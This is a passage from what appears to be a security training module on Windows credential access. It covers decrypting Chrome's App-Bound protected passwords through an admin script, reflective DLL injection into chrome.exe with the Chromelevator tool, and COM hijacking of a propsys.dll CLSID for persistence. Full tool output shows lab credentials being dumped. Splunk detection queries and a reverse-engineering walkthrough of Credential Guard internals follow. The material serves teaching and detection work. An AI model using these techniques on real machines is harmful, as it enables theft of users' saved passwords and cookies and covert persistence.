                if e.winerror == 32:
                    print("Permission denied when accessing the cookie database. This is expected if Chrome is running. Please close Chrome and try again.")
                else:
                    print(f"Permission error: {e}")


if __name__ == "__main__":
    if not is_admin():
        print("This script needs to run as administrator.")
    else:
        main()
```

</details>

<br>

As a result, when you run `chrome_v20_login_decryptor.py`, the script is able to successfully extract and decrypt the App-Bound protected passwords stored in Chrome.

```shell
C:\Users\Administrator\Desktop\v20_decrypt>python chrome_v20_login_decryptor.py

URL: https://iis.local/ | User: admin | Pass: AdminPassword
URL: https://corp.com/ | User: user01 | Pass: Mdp!2026_A
URL: https://intranet.corp.net/ | User: admin_test | Pass:  Test@1234!
URL: https://portal.corp.org/ | User: account_demo | Pass: P@ssw0rd-Dev9
URL: https://vpn.corp.io/ | User: vpn_user | Pass: Vpn#Acces_7781
URL: https://mail.corp.fr/ | User: support_user | Pass: Supp0rt!Mail_44
```

---
## No Administrative Rights + Process Injection

The second method we will study for extracting and decrypting App-Bound protected passwords from Chrome does not require administrator privileges or `NT AUTHORITY\SYSTEM`-level impersonation. The tool [Chrome-App-Bound-Encryption-Decryption](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption/tree/main) retrieves and decrypts passwords stored in Chrome by using the COM interface exposed through `IElevator2Chrome`. It achieves this by performing code injection into `chrome.exe`, specifically by injecting a reflective DLL into a suspended Chrome process created by the loader.

The reflectively loaded DLL calls `CoCreateInstance` to instantiate the `GoogleChromeElevationService` COM class, whose CLSID is `708860E0-F641-4611-8895-7D867DD3675B` (visible in `OleViewDotNet -> Local Services ->` search for `GoogleChromeElevationService`).

![image](images/module-342-062.png)

From Chrome’s perspective, the DLL then calls `QueryInterface` to obtain the `IElevator2Chrome` interface, identified by the IID `1bf5208b-295f-4992-b5f4-3a9bb6494838`, as discussed earlier. It then follows the same workflow as Chrome by invoking the COM server methods exposed to clients, namely `EncryptData` and `DecryptData`, to decrypt the `app_bound_encrypted_key` read from `Local State` and return the plaintext AES-256 master key to the payload. Using that AES key, the payload enumerates all user profiles (`Default`, `Profile 1`, etc.). For each profile, it queries the relevant SQLite databases (`Cookies`, `Login Data`, `Web Data`), decrypts the data blobs using AES-256-GCM, and formats the recovered secrets as JSON. The results are written directly to the output directory specified by the injector.

On the COM server side exposed by `elevation_service.exe`, the service receives a request that appears to originate from the legitimate `chrome.exe` binary at `C:\Program Files\Google\Chrome\Application\chrome.exe`, it therefore allows the methods exposed through the COM interface to be invoked.

Here, we use the `CORP\Jake` user context. The tool performs code injection into a suspended `chrome.exe` process, reflectively injects and executes the DLL, and then writes all exfiltrated and decrypted data to `C:\Users\jake\Desktop\chrome-injector-v0.20.0\output\Chrome`.

```shell
C:\Users\jake\Desktop\chrome-injector-v0.20.0>whoami
corp\jake


C:\Users\jake\Desktop\chrome-injector-v0.20.0>chromelevator_x64.exe -v -f chrome

_________ .__                         ___________.__                       __
\_   ___ \|  |_________  ____   _____ \_   _____/|  |   _______  _______ _/  |_  ___________
/    \  \/|  |  \_  __ \/  _ \ /     \ |    __)_ |  | _/ __ \  \/ /\__  \\   __\/  _ \_  __ \
\     \___|   Y  \  | \(  <_> )  Y Y  \|        \|  |_\  ___/\   /  / __ \|  | (  <_> )  | \/
 \______  /___|  /__|   \____/|__|_|  /_______  /|____/\___  >\_/  (____  /__|  \____/|__|
        \/     \/                   \/        \/           \/           \/
 Direct Syscall-Based Reflective Hollowing
 x64 & ARM64 | v0.20.0 by @xaitax

  ┌──── Chrome (146.0.7680.178) ───────────────────
  │ Creating suspended process: C:\Program Files\Google\Chrome\Application\chrome.exe
  │   [+] Process created (PID: 668)
  │   [+] IPC pipe established: \\.\pipe\chrome.sync.45885.4296.97A0
  │ Deriving runtime decryption keys...
  │   [+] Payload decrypted (1049 KB)
  │   [+] Bootstrap entry point resolved (offset: 0x2f3b4)
  │ Allocating memory in target process via syscall...
  │   [+] Memory allocated at 0x249d6dc0000 (1052 KB)
  │   [+] Payload + parameters written
  │   [+] Memory protection set to PAGE_EXECUTE_READ
  │ Creating remote thread via syscall...
  │   [+] Thread created (entry: 0x249d6def3b4)
  │ Awaiting payload connection...
  │   [+] Payload connected
  │ Running in Chrome
  │
  │ App-Bound Encryption Key
  │ 7B01B666C1B88BECA73EFFD622FA498FE9F6902BF2AE79E885C2733390263BCA
  │
  ├── Default
  │   Cookies     1
  │   Passwords   1
  │ Extracting comprehensive fingerprint...
  │ Fingerprint saved to fingerprint.json
  │
  └── 1 cookies, 1 passwords (1 profile)
      C:\Users\jake\Desktop\chrome-injector-v0.20.0\output\Chrome
```

Reviewing the `passwords.json` file shows that the tool successfully extracted and decrypted the passwords, even though they were App-Bound protected.

```shell
C:\> type C:\Users\jake\Desktop\chrome-injector-v0.20.0\output\Chrome\Default\passwords.json
[
{"url":"https://internal-server.corp.co/","user":"Jake","pass":"SecurePassword123@"}
]
```

---
## No Administrative Rights + COM Hijacking

Process injection is highly detectable by memory scanners and security products that can, for example, rely on `ETW-TI`. This provider exposes tamper-resistant telemetry that captures the API activity commonly associated with code injection. To reduce that visibility while still communicating with `elevation_service.exe` as `chrome.exe`, an attacker can instead use COM hijacking by registering a per-user COM class in a user-writable Registry location, so Windows resolves the COM server from the current user hive before the machine-wide hive.

When the process is not elevated, Windows resolves COM registrations under `HKEY_CURRENT_USER` before `HKEY_LOCAL_MACHINE`, which can cause Chrome to load an attacker-controlled DLL instead of the legitimate component. Once loaded into `chrome.exe`, the DLL effectively executes under Chrome’s identity and can call Chrome’s elevated App-Bound decryption service via its COM interface. Because the request originates from the legitimate `chrome.exe` process, it passes caller validation, and the elevated service performs the two-layer `DPAPI` unwrapping, first under the system context and then under the user context, before returning the plaintext key material. With that key, the DLL can decrypt sensitive Chrome data such as credentials and cookies stored in SQLite databases. Since the COM hijack remains in place, the malicious DLL is automatically loaded again on subsequent Chrome launches, providing persistence and enabling ongoing collection of saved secrets. This technique is illustrated in [the following blog post by Devoteam](https://www.devoteam.com/expert-view/contournement-du-chiffrement-app-bound-sur-google-chrome-sans-droits-administrateurs/).

Under `HKLM\Software\Classes\CLSID`, the CLSID `{1f486a52-3cb1-48fd-8f50-b8dc300d9f9d}` points to `%SystemRoot%\System32\propsys.dll`, but an attacker can register a per-user COM class with the same CLSID under `HKCU\Software\Classes\CLSID` and set its `InprocServer32` value to the path of a hijacked DLL. Because Chrome resolves COM registrations in `HKCU` before `HKLM`, it will load the attacker-controlled DLL in-process instead of `propsys.dll`, enabling the DLL to communicate with `elevation_service.exe` over COM. Since the COM call is issued from the legitimate `chrome.exe` process, the service treats it as a valid Chrome caller without requiring any payload injection into `chrome.exe`.

---
## Detection Opportunities

<u>Within the test VM, we can locate the compiled sample program and tools at the following paths:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code> for which inbound and outbound traffic is allowed. You can then access the Splunk web interface from your browser outside of RDP at <code>http://10.XX.XX.XX:8000/en-US/app/search/</code>.</p>
    </div>
</div>

---
#### Depicting Reflective DLL Activity

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Make sure Chrome is not already running in your session so that there are fewer events in Process Monitor, which will make it easier to observe the activity of the suspended <code>chrome.exe</code> process.</p>
    </div>
</div>

To illustrate the analysis of the DLL reflectively loaded into `chrome.exe`, we can use `ProcMon64.exe` and configure it to filter for only the processes whose names contain `chrome`.

![](images/module-342-063.png)

We can then launch the [Chrome Elevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption) tool as follows:

```shell
C:\Users\Administrator\Desktop\v20_decrypt\chrome-injector-v0.20.0> chromelevator_x64.exe -v -f chrome
```

You can view an event call stack by double-clicking the event and opening the `Stack` tab. Activity from the DLL injected into `chrome.exe` can be identified by a call stack whose first frame does not resolve to a module symbol. This indicates that the executing code is not backed by a legitimate module loaded in `chrome.exe`, meaning the activity originates from code that was injected directly into memory at runtime. Here, we can see that the injected DLL loads `bcrypt.dll` by calling `LoadLibraryA`.

![](images/module-342-066.png)

The following DLLs are the ones loaded by the reflectively loaded DLL that the `Chrome Elevator` tool executed directly in memory.

![](images/module-342-065.png)

We can see below that the suspended `chrome.exe` process is resolving the `IElevator2Chrome` COM interface to retrieve the information required for marshalling (TypeLib, `ProxyStubClsid32`, version, and so on). This will later allow it to obtain an instance of the COM object and invoke its methods through the COM runtime. These registry accesses are triggered by a call to [CoCreateInstance](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance) from the injected DLL, as we can see in the call stack.

![](images/module-342-064.png)

---
#### Pipe Creation

The `Chrome Elevator` tool creates a named pipe to receive data exfiltrated by the reflectively injected DLL inside the suspended `chrome.exe` process. Since these pipes include `chrome` in their name, we can look for their creation operations by filtering for named pipes that contain `chrome`.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=17 chrome PipeName="*chrome*"
| table _time host ComputerName User Image ProcessId ProcessGuid PipeName
```

![](images/module-342-067.png)

---
#### COM Class Hijacking: propsys.dll

With the following Splunk query, you can hunt for Registry value writes, modifications, or deletions under the `HKCU` hive that target the CLSID `{1f486a52-3cb1-48fd-8f50-b8dc300d9f9d}` in order to detect attempts to hijack `propsys.dll`.

```spl
index=main source="WinEventLog:Microsoft-Windows-Sysmon/Operational" (EventCode=12 OR EventCode=13 OR EventCode=14) "HKU\*\{1f486a52-3cb1-48fd-8f50-b8dc300d9f9d}"
| table _time host ComputerName User Image ProcessId ProcessGuid EventType TargetObject
```

![](images/module-342-068.png)


# VBS-based Mitigations: Credential Guard
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **lsaiso.exe.i64**: `C:\Users\Administrator\Desktop\Reversing\lsaiso.exe.i64`
- **msv1_0.dll.i64**: `C:\Users\Administrator\Desktop\Reversing\msv1_0.dll.i64`

---

## Virtualization-Based Security (VBS)

[Virtualization-Based Security](https://learn.microsoft.com/en-us/windows-hardware/design/device-experiences/oem-vbs), or VBS, is a Windows security architecture built on top of the [Hyper-V type-1 hypervisor](https://learn.microsoft.com/en-us/windows-server/administration/performance-tuning/role/hyper-v-server/architecture), commonly referred to as the Ring -1 layer. It partitions the system into hardware-enforced isolation domains, which prevents even highly privileged code in the normal OS from freely accessing protected memory regions or sensitive secrets. These isolation domains are called [Virtual Trust Levels](https://learn.microsoft.com/en-us/virtualization/hyper-v-on-windows/tlfs/vsm#virtual-trust-level-vtl), or VTLs. `VTL0` is the standard Windows environment and includes regular kernel-mode code such as `ntoskrnl.exe`, as well as Ring 3 user-mode processes such as `lsass.exe`, `winlogon.exe`, `MsMpEng.exe`, and `fontdrvhost.exe`. `VTL1` is the more trusted environment and hosts the Secure Kernel in kernel mode, along with Isolated User Mode, or IUM, processes in user mode such as `LSAISO.exe`, used by Credential Guard and other isolated components. The diagram below shows that both `VTL1` and `VTL0` still have their own Ring 0 and Ring 3 contexts, but the hypervisor enforces a strict boundary between `VTL0` and `VTL1`, which prevents `VTL0`, even with `NT AUTHORITY\SYSTEM` privileges or kernel-mode code execution, from directly reading or modifying sensitive `VTL1` memory.

![](images/module-342-072.png)

Access between VTLs follows a strict hierarchy enforced by the hypervisor. A higher VTL is more privileged and can, when required, access, observe, or control a lower VTL, but the reverse is not allowed. On the other side, `ntoskrnl.exe` and other standard Windows components running in `VTL0` **cannot** read or modify the memory or execution state of `VTL1`, even with high privileges such as `NT AUTHORITY\SYSTEM`, and not even with Ring 0 code execution, for example through a vulnerable signed driver, because the isolation is enforced at the hardware level through virtualization.

`VTLs` can be viewed as minimal virtualized partitions, each with its own physical memory address space. `Hyper-V` maintains isolation between `VTLs` by using [Second Level Address Translation (SLAT)](https://en.wikipedia.org/wiki/Second_Level_Address_Translation) to control how memory is mapped and accessed across trust boundaries.

`VTL1` is intended to protect secrets and facilitate integration of some mitigations such as [Credential Guard](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/) and [Control-Flow Enforcement Technology (CET)](https://research.meekolab.com/control-flow-enforcement-on-windows-with-cfg-and-intel-cet), and it can interact with `VTL0` through controlled communication mechanisms, but `VTL0` never has direct access to secrets stored in `VTL1`. In the case of `CET`, the shadow stacks that mirror the state of the normal-mode stacks reside in `VTL1`.

---
## Credential Guard

[Credential Guard](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/) is one of the mitigations built on VBS. It was introduced in Windows 10 and Windows Server 2016, and it isolates and protects credential material from the rest of the operating system.

In practice, Credential Guard relocates sensitive secrets such as NTLM hashes and Kerberos tickets into VTL1, where they are handled by `LsaIso.exe` running in Isolated User Mode (IUM). The following diagram shows that the normal Windows environment stays in VTL0 (where `lsass.exe` runs), while the Hyper-V type-1 hypervisor (Ring −1) enforces isolation between VTL0 and VTL1. As a result, even with local admin privileges, `SYSTEM`, or Ring 0 code execution, an attacker cannot directly dump credentials from `lsass.exe` because the secrets are no longer stored there; `lsass.exe` can only communicate with `LsaIso.exe` via a controlled ALPC/RPC channel (`LSA_ISO_RPC_SERVER`) across the VTL boundary.

![](images/module-342-071.png)

Credential Guard is enabled on `ACADEMY-CATA-EMPWS`. Using System Informer, you can confirm this by seeing both `lsass.exe` processes and `LsaIso.exe` running.

![](images/module-342-070.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that for this lab, TPM is not enabled on <code>ACADEMY-CATA-EMPWS</code>. As a result, Credential Guard is not fully enabled, but it is still sufficient for the purposes of this module.</p>
    </div>
</div>

You can also check whether Credential Guard is enabled by using `msinfo32`:

![](images/module-342-069.png)

Let’s now open `LsaIso.exe` and one of the authentication packages in IDA and take a closer look at how `lsass.exe` and `lsaiso.exe` interact.

---
## `LsaIso.exe`

We start from the `wmain` entry point of `LsaIso.exe`. If Credential Guard is enabled (the `-CredGuard` argument is provided), the global variable `g_fCredGuardEnabled` is set to `1`.

```cpp
__int64 __fastcall wmain(int a1, __int64 a2)
{

  // <SNIP>

  if ( !_wcsicmp(*(const wchar_t **)(a2 + 8), L"-CredGuard") )
      {
        g_fCredGuardEnabled = 1;
        goto LABEL_10;
      }

  // <SNIP>
```

The next critical step is process protection: `LsaIso.exe` marks itself as a critical process, then checks that it is a Secure Process and that it is running as a [Trustlet](https://learn.microsoft.com/en-us/windows/win32/procthread/isolated-user-mode--ium--processes), meaning an IUM process in VTL1 user mode.

```cpp
// <SNIP

RtlSetProcessIsCritical(1, 0, 0);
if (IsSecureProcess())
  NtQuerySystemInformation(SystemObjectInformation | 0x80, &SystemInformation, 2, &ReturnLength);
v13 = BYTE1(SystemInformation) != 0;

// <SNIP>
```

Then, using [RpcServerUseProtseqEpW](https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcserveruseprotseqepw), `LsaIso.exe` opens a local RPC server over [ncalrpc](https://learn.microsoft.com/en-us/windows/win32/midl/ncalrpc), which maps to the ALPC transport used for local calls. This is where `LsaIso.exe` exposes its RPC endpoints, which VTL0 clients will later reach through a binding handle.

```cpp
// <SNIP>

v14 = RpcServerUseProtseqEpW((RPC_WSTR)L"ncalrpc", 0xA, Endpoint, 0);
if (v14) return STATUS_UNSUCCESSFUL;

// <SNIP>
```

If we inspect the endpoint value, we see it is `LSA_ISO_RPC_SERVER`. This is the local RPC endpoint name for the `ncalrpc` protocol sequence, in other words the **ALPC port name** on which `LsaIso.exe` publishes its RPC interfaces.

```text
.data:0000000140048340 Endpoint:                               ; DATA XREF: wmain+2A2↑o
.data:0000000140048340                 text "UTF-16LE", 'LSA_ISO_RPC_SERVER',0
.data:0000000140048366                 align 8
```

Next, `LsaIso.exe` builds the “support functions” callback table (`LsaIsoEncryptPassword`, `LsaIsoDecryptPassword`, `LsaIsoEncrypt`, `LsaIsoDecrypt`, etc.). This table is then provided to IUM subsystems so they can encrypt, decrypt, randomize contexts, and manipulate sensitive blobs while staying inside VTL1.

```cpp
// <SNIP>

*(_QWORD*)&v27 = LsaIsoEncryptPassword;
*((_QWORD*)&v27 + 1) = LsaIsoDecryptPassword;
*(_QWORD*)&v28 = &LsaIsoEncrypt;
*((_QWORD*)&v28 + 1) = LsaIsoDecrypt;
*(_QWORD*)&v29 = LsaIsoEncryptAsymmetricKeyBlob;
*((_QWORD*)&v29 + 1) = LsaIsoDecryptAsymmetricKeyBlob;
v30 = LsaIsoRandomizeContext;

// <SNIP>
```

`LsaIso` then moves on to RPC interface registration. When `g_fCredGuardEnabled` is set, `LSAISO.exe` initializes and registers the IUM interfaces tied to Credential Guard, including NTLM and Kerberos, as well as providers such as CloudAP, via functions like `NtlmIumRpcInit`, `KerbClientIumRpcInit`, and `BCryptIumRpcInit`.

```cpp
// <SNIP>

if (g_fCredGuardEnabled) {
  RpcServerRegisterIf(&unk_140035050, 0, 0);
  
  // <SNIP>
  
  NtlmIumRpcInit((const _LsaIsoSupportFunctions*)&v27);
  KerbClientIumRpcInit((const _LsaIsoSupportFunctions*)&v27);

  // <SNIP>
  RpcServerRegisterIf(&unk_140034D30, 0, 0);

  // <SNIP>
  CloudApIumRpcInit((const _LsaIsoSupportFunctions*)&v27);
}

// <SNIP>

BCryptIumRpcInit((const _LsaIsoSupportFunctions*)&v27);
RpcServerRegisterIf(&unk_1400352B0, 0, 0);

// <SNIP>
```

These initialization routines also call `RpcServerRegisterIf` internally to register their interfaces. For instance, if we look at `NtlmIumRpcInit`, it calls `RpcServerRegisterIf` with a pointer to the interface descriptor.

```cpp
int __fastcall NtlmIumRpcInit(const struct _LsaIsoSupportFunctions *a1)
{
  
 // <SNIP>

  NtlmSharedInit(&v5);
  v3 = (unsigned int)RpcServerRegisterIf(&rpcServerInterface, 0i64, 0i64);
  NtlmTraceStatusViaWpp("NtlmIumRpcInit", 67i64, v3);
  if ( (_DWORD)v3 )
    return I_RpcMapWin32Status(v3);
  else
    return ((__int64 (__fastcall *)(__int64 *))qword_140048C68)(&qword_140048A70);
}
```

`pRpcServerInterface` points to an [RPC_SERVER_INTERFACE](https://microsoft.github.io/windows-docs-rs/doc/windows/Win32/System/Rpc/struct.RPC_SERVER_INTERFACE.html) structure. The interface descriptor includes two GUIDs: the RPC interface UUID that the client must use and the `TransferSyntax` UUID, which identifies the RPC serialization format, typically NDR. In this case, the interface UUID is the one the VTL0 client uses when it needs to perform NTLM/MSV1_0 operations that, under Credential Guard, are redirected into `LsaIso.exe`.

```text
.rdata:00000001400394F0 ; _RPC_SERVER_INTERFACE pRpcServerInterface
.rdata:00000001400394F0 pRpcServerInterface dd 60h                  ; Length
.rdata:00000001400394F0                                         ; DATA XREF: NtlmIumRpcInit(_LsaIsoSupportFunctions const *)+BC↑o
.rdata:00000001400394F0                                         ; .rdata:_MIDL_STUB_DESC const NtlmRpc::NtlmIum_StubDesc↑o
.rdata:00000001400394F4                 dd 45527AE0h            ; InterfaceId.SyntaxGUID.Data1
.rdata:00000001400394F8                 dw 2A7Dh                ; InterfaceId.SyntaxGUID.Data2
.rdata:00000001400394FA                 dw 4CECh                ; InterfaceId.SyntaxGUID.Data3
.rdata:00000001400394FC                 db 0B2h, 14h, 73h, 9Fh, 41h, 59h, 0C3h, 92h; InterfaceId.SyntaxGUID.Data4
.rdata:0000000140039504                 dw 1                    ; InterfaceId.SyntaxVersion.MajorVersion
.rdata:0000000140039506                 dw 0                    ; InterfaceId.SyntaxVersion.MinorVersion
.rdata:0000000140039508                 dd 8A885D04h            ; TransferSyntax.SyntaxGUID.Data1
.rdata:000000014003950C                 dw 1CEBh                ; TransferSyntax.SyntaxGUID.Data2
.rdata:000000014003950E                 dw 11C9h                ; TransferSyntax.SyntaxGUID.Data3
.rdata:0000000140039510                 db 9Fh, 0E8h, 8, 0, 2Bh, 10h, 48h, 60h; TransferSyntax.SyntaxGUID.Data4
.rdata:0000000140039518                 dw 2                    ; TransferSyntax.SyntaxVersion.MajorVersion
.rdata:000000014003951A                 dw 0                    ; TransferSyntax.SyntaxVersion.MinorVersion
.rdata:000000014003951C                 db 4 dup(0)
.rdata:0000000140039520                 dq offset ?NtlmIum_v1_0_DispatchTable@NtlmRpc@@3URPC_DISPATCH_TABLE@@B; DispatchTable ; RPC_DISPATCH_TABLE const NtlmRpc::NtlmIum_v1_0_DispatchTable
.rdata:0000000140039528                 dd 0                    ; RpcProtseqEndpointCount
.rdata:000000014003952C                 db 4 dup(0)
.rdata:0000000140039530                 dq 0                    ; RpcProtseqEndpoint
.rdata:0000000140039538                 dq 0                    ; DefaultManagerEpv
.rdata:0000000140039540                 dq offset ?NtlmIum_ServerInfo@NtlmRpc@@3U_MIDL_SERVER_INFO_@@B; InterpreterInfo
.rdata:0000000140039548                 dd 6000000h             ; Flags
.rdata:000000014003954C                 db 4 dup(0)
```

The RPC interface UUID here is `{45527AE0-2A7D-4CEC-B214-739F4159C392}`. This is the interface used when a VTL0 client needs to run NTLM/MSV1_0 operations that, with Credential Guard enabled, are executed inside `LSAISO.exe`.

If we inspect the associated `RPC_DISPATCH_TABLE` for this NTLM IUM interface, we see that `DispatchTableCount` is `0x13`, meaning 19 entries. In practice, this usually maps to `opnum` values from 0 to 18. So, this RPC interface exposes 19 procedures.

```text
.rdata:0000000140039D60 ?NtlmIum_v1_0_DispatchTable@NtlmRpc@@3URPC_DISPATCH_TABLE@@B dd 13h                  ; DispatchTableCount
.rdata:0000000140039D60                                         ; DATA XREF: .rdata:0000000140038D88↑o
.rdata:0000000140039D60                                         ; .rdata:pRpcServerInterface↑o
.rdata:0000000140039D64                 db 4 dup(0)
.rdata:0000000140039D68                 dq offset qword_140049180; DispatchTable
.rdata:0000000140039D70                 dq 0                    ; Reserved
```

To see the actual procedure list, we can inspect the `InterpreterInfo` field in `pRpcServerInterface`. This points to `?NtlmIum_ServerInfo@NtlmRpc@@3U_MIDL_SERVER_INFO_@@B`, and we do indeed find the 19 routines exposed by `LsaIso.exe`. `off_1400348E0` groups the server-side implementations that are invoked to perform sensitive NTLM operations in the isolated environment, including context handling (`NtlmIumGetContext`), protection and comparison of credential material (`NtlmIumProtectCredential`, `NtlmIumProtectSspCredentialPassword`, `NtlmIumCompareCredentials`, `NtlmIumComparePasswordToProtectedPassword`), challenge-response computation and session key derivation (`NtlmIumLm20GetNtlm3ChallengeResponse`, `NtlmIumCalculateNtResponse`, `NtlmIumCalculateUserSessionKeyNt`), interactive and network password validation, and multiple Credential Guard-related secret and key management operations (`NtlmIumDecryptDpapiMasterKey`, `NtlmIumGenerateRootSecret`, `NtlmIumGetCredentialKey`, plus OWF conversions and derivations).

```text
.rdata:00000001400348C8                 dq offset ?NtlmIum_ServerInfo@NtlmRpc@@3U_MIDL_SERVER_INFO_@@B ; _MIDL_SERVER_INFO_ const NtlmRpc::NtlmIum_ServerInfo
.rdata:00000001400348D0                 db    0
.rdata:00000001400348D1                 db    0
.rdata:00000001400348D2                 db    0
.rdata:00000001400348D3                 db    0
.rdata:00000001400348D4                 db    0
.rdata:00000001400348D5                 db    0
.rdata:00000001400348D6                 db    0
.rdata:00000001400348D7                 db    0
.rdata:00000001400348D8 ; void (*const near * const NtlmRpc::RundownRoutines)(void *)
.rdata:00000001400348D8 ?RundownRoutines@NtlmRpc@@3QBQ6AXPEAX@ZB dq offset LSA_ISO_CLIENT_CONTEXT_rundown
.rdata:00000001400348D8                                         ; DATA XREF: .rdata:0000000140034860↑o
.rdata:00000001400348E0 off_1400348E0   dq offset NtlmIumGetContext
.rdata:00000001400348E0                                         ; DATA XREF: .rdata:0000000140039558↓o
.rdata:00000001400348E8                 dq offset NtlmIumProtectCredential
.rdata:00000001400348F0                 dq offset NtlmIumLm20GetNtlm3ChallengeResponse
.rdata:00000001400348F8                 dq offset NtlmIumCalculateNtResponse
.rdata:0000000140034900                 dq offset NtlmIumCalculateUserSessionKeyNt
.rdata:0000000140034908                 dq offset NtlmIumPasswordValidateInteractive
.rdata:0000000140034910                 dq offset NtlmIumPasswordValidateNetwork
.rdata:0000000140034918                 dq offset NtlmIumIsGMSACred
.rdata:0000000140034920                 dq offset NtlmIumMakeSecretPasswordNT5
.rdata:0000000140034928                 dq offset NtlmIumCompareCredentials
.rdata:0000000140034930                 dq offset NtlmIumDecryptDpapiMasterKey
.rdata:0000000140034938                 dq offset NtlmIumGenerateRootSecret
.rdata:0000000140034940                 dq offset NtlmIumGetCredentialKey
.rdata:0000000140034948                 dq offset NtlmIumUpdateSharedConfiguration
.rdata:0000000140034950                 dq offset NtlmIumMakeOwfsFromIumSupplementalCredential
.rdata:0000000140034958                 dq offset NtlmIumMakeOwfsFromIumEncryptedPassword
.rdata:0000000140034960                 dq offset NtlmIumConvertCredManPasswordToSupplementalCredential
.rdata:0000000140034968                 dq offset NtlmIumProtectSspCredentialPassword
.rdata:0000000140034970                 dq offset NtlmIumComparePasswordToProtectedPassword
```

Back in `LsaIso.exe`, the most important phase is bringing the RPC server into a listening state, syncing readiness, and then blocking the main thread while waiting on the server. When shutting down, `LSAISO.exe` unregisters the interfaces and runs the cleanup routines (`NtlmIumRpcCleanup`, `KerbClientIumRpcCleanup`, `BCryptIumRpcCleanup`), which corresponds to a clean teardown of the VTL1 RPC/IUM infrastructure.

```cpp
// <SNIP>

v18 = RpcServerListen(1, 0x4D2, 1);
if (!v18) {
  StartDisableCredentialGuardWatcher(&hObject);
  SignalLsaIsoReady();
  RpcMgmtWaitServerListen();
}
RpcServerUnregisterIf(&unk_1400352B0, 0, 0);
BCryptIumRpcCleanup();
if (g_fCredGuardEnabled) {
  RpcServerUnregisterIf(&unk_140034D30, 0, 0);
  KerbClientIumRpcCleanup();
  NtlmIumRpcCleanup();
  RpcServerUnregisterIf(&unk_140035050, 0, 0);
}

// <SNIP>
```
---
## `msv1_0.dll`

On the authentication package side, in `msv1_0.dll`, we can use `NtlmCredIsoIum::CalculateNtResponse` as a representative example. This routine generates the NTLM response to a server challenge during NTLM authentication when Credential Guard is enabled.

`NtlmCredIsoIum::CalculateNtResponse` performs a remote RPC call through [NdrClientCall3](https://learn.microsoft.com/en-us/windows/win32/api/rpcndr/nf-rpcndr-ndrclientcall3).

```cpp
__int64 __fastcall NtlmCredIsoIum::CalculateNtResponse(
        #234 *this,
        struct _CLEAR_BLOCK *a2,
        struct _MSV1_0_SECRETS_WRAPPER *a3,
        struct _LM_RESPONSE *a4)
{
  unsigned int Pointer; // ebx

  if ( *((_BYTE *)a3 + 8) )
  {
    TraceRpcStart("NtlmCredIsoIum::CalculateNtResponse");
    Pointer = (unsigned int)NdrClientCall3(
                              (MIDL_STUBLESS_PROXY_INFO *)&`anonymous namespace'::NtlmIum_ProxyInfo,
                              3u,
                              0i64,
                              *((_QWORD *)this + 2),
                              a2,
                              a3,
                              a4).Pointer;
    TraceRpcEnd("NtlmCredIsoIum::CalculateNtResponse");
  }
  else
  {
    Pointer = (*(__int64 (__fastcall **)(_QWORD))(**((_QWORD **)this + 1) + 0x28i64))(*((_QWORD *)this + 1));
  }
  NtlmTraceStatusViaWpp("NtlmCredIsoIum::CalculateNtResponse", 0x2A, Pointer);
  return Pointer;
}
```

In `NdrClientCall3`, the `NtlmIum_ProxyInfo` parameter is the MIDL client proxy descriptor that determines how the RPC call is marshaled and which interface it targets. It is a [MIDL_STUBLESS_PROXY_INFO](https://microsoft.github.io/windows-docs-rs/doc/windows/Win32/System/Rpc/struct.MIDL_STUBLESS_PROXY_INFO.html) structure, and it references the procedure format strings (`ProcFormatString`), the offset table (`FormatStringOffset`), and the stub descriptor (`NtlmIum_StubDesc`) that ultimately ties the call to a specific RPC interface.

```text
.rdata:0000000180068380 ?NtlmIum_ProxyInfo@?A0x073a2221@@3U_MIDL_STUBLESS_PROXY_INFO@@B MIDL_STUBLESS_PROXY_INFO <offset ?NtlmIum_StubDesc@?A0x073a2221@@3U_MIDL_STUB_DESC@@B,\
.rdata:0000000180068380                                         ; DATA XREF: NtlmCredIsoIum::CalculateNtResponse(_CLEAR_BLOCK *,_MSV1_0_SECRETS_WRAPPER *,_LM_RESPONSE *)+67↑o
.rdata:0000000180068380                                         ; NtlmCredIsoIum::CalculateUserSessionKeyNt(_LM_RESPONSE *,_MSV1_0_SECRETS_WRAPPER *,_USER_SESSION_KEY *)+67↑o ...
.rdata:0000000180068380                                           offset unk_18006FBF2, offset unk_18006F7F0, \ ; _MIDL_STUB_DESC const `anonymous namespace'::NtlmIum_StubDesc
.rdata:0000000180068380                                           offset unk_18006FB00, 2, \
.rdata:0000000180068380                                           offset unk_1800691C0>
```

The most important field in `NtlmIum_StubDesc` is the first pointer, `RpcInterfaceInformation`. This points to an `RPC_CLIENT_INTERFACE` style structure that holds the interface UUID (IID) and version that the client uses for the call.

```text
.rdata:0000000180068670 ?NtlmIum_StubDesc@?A0x073a2221@@3U_MIDL_STUB_DESC@@B dq offset stru_180069260   <-----
.rdata:0000000180068670                                         ; DATA XREF: .rdata:_MIDL_STUBLESS_PROXY_INFO const `anonymous namespace'::NtlmIum_ProxyInfo↑o
.rdata:0000000180068678                 dq offset MIDL_user_allocate
.rdata:0000000180068680                 dq offset MIDL_user_free
.rdata:0000000180068688                 dq offset unk_1800803A8
```

At `stru_180069260`, the interface UUID and version can be read directly. Here, `InterfaceId.SyntaxGUID` is `{45527AE0-2A7D-4CEC-B214-739F4159C392}`. This matches the MSV/NTLM IUM interface UUID we previously identified in `LsaIso.exe`.

```text
